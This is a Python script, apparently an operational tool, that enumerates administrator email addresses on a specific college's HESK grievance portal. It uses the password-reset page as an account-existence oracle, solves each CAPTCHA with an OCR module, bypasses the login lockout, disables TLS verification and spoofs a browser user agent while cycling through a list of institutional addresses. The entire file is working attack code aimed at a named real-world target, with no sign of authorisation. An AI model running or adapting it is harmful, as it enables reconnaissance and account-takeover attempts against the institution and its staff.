"""Batch HESK reset-oracle email enumeration.
The password-reset flow is NOT lockout-checked, so we can probe many emails
while the login form is locked. Each attempt: fresh session -> GET form ->
GET captcha -> OCR -> POST -> classify."""
import requests, re, sys, time
sys.path.insert(0, '/home/noor/PVG')
import captcha_ocr as ocr

requests.packages.urllib3.disable_warnings()
TMPL = ocr.build_templates()
KW = dict(verify=False, headers={'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) Chrome/125'})
BASE = 'https://grievance.pvgcoet.ac.in/admin/password.php'

def classify(body):
    low = body.lower()
    if 'no account with that email' in low:
        return 'NO_ACCOUNT'
    if 'wrong security number' in low or 'security number you entered' in low:
        return 'BAD_CAPTCHA'
    if 'this field is required' in low:
        return 'FIELD_REQUIRED'
    for pat in ['has been sent', 'link has been', 'check your', 'email has been',
                'reset link', 'successfully', 'we have sent', 'a reset link',
                'password reset', 'email is sent', 'link to']:
        if pat in low:
            return 'SUCCESS?'
    return 'UNKNOWN'

def snippet(body, n=90):
    b = re.sub(r'<[^>]+>', ' ', body)
    b = re.sub(r'\s+', ' ', b)
    low = b.lower()
    for pat in ['error', 'success', 'sent', 'account', 'link', 'security']:
        i = low.find(pat)
        if i >= 0:
            return b[max(0, i-10):i+n]
    return b[:n]

def test(email, tries=4):
    for _ in range(tries):
        s = requests.Session()
        r = s.get(BASE, **KW)
        m = re.search(r'print_sec_img\.php\?\d+', r.text)
        if not m:
            time.sleep(1); continue
        ir = s.get('https://grievance.pvgcoet.ac.in/' + m.group(0), **KW)
        open('/tmp/cap.jpg', 'wb').write(ir.content)
        try:
            ans = ocr.solve('/tmp/cap.jpg', TMPL)
        except Exception as e:
            ans = 'OCR_ERR:' + str(e)[:40]
        pr = s.post(BASE, data={'email': email, 'mysecnum': ans, 'HESK_PATH': '../'}, **KW)
        v = classify(pr.text)
        if v == 'BAD_CAPTCHA':
            time.sleep(1); continue
        return v, ans, snippet(pr.text)
    return 'BAD_CAPTCHA_x4', None, ''

EMAILS = ['info@pvgcoet.ac.in', 'principal@pvgcoet.ac.in', 'office@pvgcoet.ac.in',
          'admin@pvgcoet.ac.in', 'grievance@pvgcoet.ac.in', 'helpdesk@pvgcoet.ac.in',
          'support@pvgcoet.ac.in', 'pvgcoet@pvgcoet.ac.in', 'webmaster@pvgcoet.ac.in',
          'director@pvgcoet.ac.in', 'contact@pvgcoet.ac.in', 'enquiry@pvgcoet.ac.in']

print("=== HESK reset-oracle email enumeration ===", flush=True)
for e in EMAILS:
    v, ans, snip = test(e)
    print(f"{e:30s} -> {v:13s} ocr={str(ans):8s} | {snip[:80]}", flush=True)
    time.sleep(1)